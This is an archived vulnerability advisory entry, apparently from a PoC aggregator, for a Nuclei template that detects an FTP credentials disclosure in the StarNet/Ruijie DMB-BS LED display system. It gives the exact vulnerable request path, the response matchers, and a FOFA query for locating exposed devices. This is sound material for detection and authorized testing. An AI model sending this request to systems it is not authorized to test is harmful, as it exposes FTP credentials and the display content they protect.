---
title: 'starnet-dmb-bs-ftp-credentials-disclosure: StarNet DMB-BS - FTP Credentials Disclosure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: StarNet DMB BS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/starnet-dmb-bs-ftp-credentials-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/9cQXv7nuRcn63II0Xp9Sq4B0e8fzvV9r2EV3gDA0TOZBwiKb9YCOUBgJK0ZC0xsTnFZZsocCRRg15nGhUcWHCYMHHoVC4_EqXaBSy9towKzB73uXWCohDuvu8A9UDw
references:
- https://pentest-tools.com/vulnerabilities-exploits/starnet-dmb-bs-ftp-credentials-disclosure_27160
- https://s4e.io/tools/starnet-dmb-bs-ftp-credentials-disclosure-detection-scanner
- https://cve.imfht.com/poc_detail/02db979b179f82959faf644ed146e5953873c77c
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.3
---

# starnet-dmb-bs-ftp-credentials-disclosure: StarNet DMB-BS - FTP Credentials Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9cQXv7nuRcn63II0Xp9Sq4B0e8fzvV9r2EV3gDA0TOZBwiKb9YCOUBgJK0ZC0xsTnFZZsocCRRg15nGhUcWHCYMHHoVC4_EqXaBSy9towKzB73uXWCohDuvu8A9UDw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：StarNet DMB BS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The StarNet Ruijie DMB-BS LED Display System contains a security vulnerability in its taskexport interface that allows unauthorized access to FTP server credentials and connection parameters. This exposure enables potential attackers to gain unauthorized access to the FTP server, potentially compromising the integrity and content of the LED display system.

## PoC

```yaml
id: starnet-dmb-bs-ftp-credentials-disclosure

info:
  name: StarNet DMB-BS - FTP Credentials Disclosure
  author: brucelsone
  severity: medium
  description: |
    The StarNet Ruijie DMB-BS LED Display System contains a security vulnerability in its taskexport interface that allows unauthorized access to FTP server credentials and connection parameters. This exposure enables potential attackers to gain unauthorized access to the FTP server, potentially compromising the integrity and content of the LED display system.
  reference:
    - https://www.ddpoc.com/DVB-2024-7055.html
    - https://blog.csdn.net/shelter1234567/article/details/145521914
  metadata:
    verified: true
    max-request: 1
    fofa-query: (app="STAR_NET-数字标牌系统" || -欢迎! -- BS3.2.02.38447- || icon_hash="-260118452")
  tags: starnet,ruijie,ftp,password,exposures,vuln

http:
  - method: GET
    path:
      - "{{RootURL}}/dmb/out/taskexport.jsp?taskcode"

    matchers:
      - type: dsl
        dsl:
          - "contains(content_type, 'text/xml')"
          - "contains_all(body, 'user=','tasks version')"
          - "status_code == 200"
        condition: and
# digest: 4b0a00483046022100a88b9431b3a2a9cdf75fd438bca152e79dbd8e1a3bbaeb7389ad5a57ab3ffe73022100ee271f64de6e2b844dbd206bea0a9044b7d00b2e0a656e981177c1e5e803dc24:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_starnet-dmb-bs-ftp-credentials-disclosure-starnet-dmb-bs-ftp-credentials-disclosure.yaml`](../../pocs/2025/2025_starnet-dmb-bs-ftp-credentials-disclosure-starnet-dmb-bs-ftp-credentials-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/starnet-dmb-bs-ftp-credentials-disclosure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/starnet-dmb-bs-ftp-credentials-disclosure_27160
- https://s4e.io/tools/starnet-dmb-bs-ftp-credentials-disclosure-detection-scanner
- https://cve.imfht.com/poc_detail/02db979b179f82959faf644ed146e5953873c77c
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.2.3
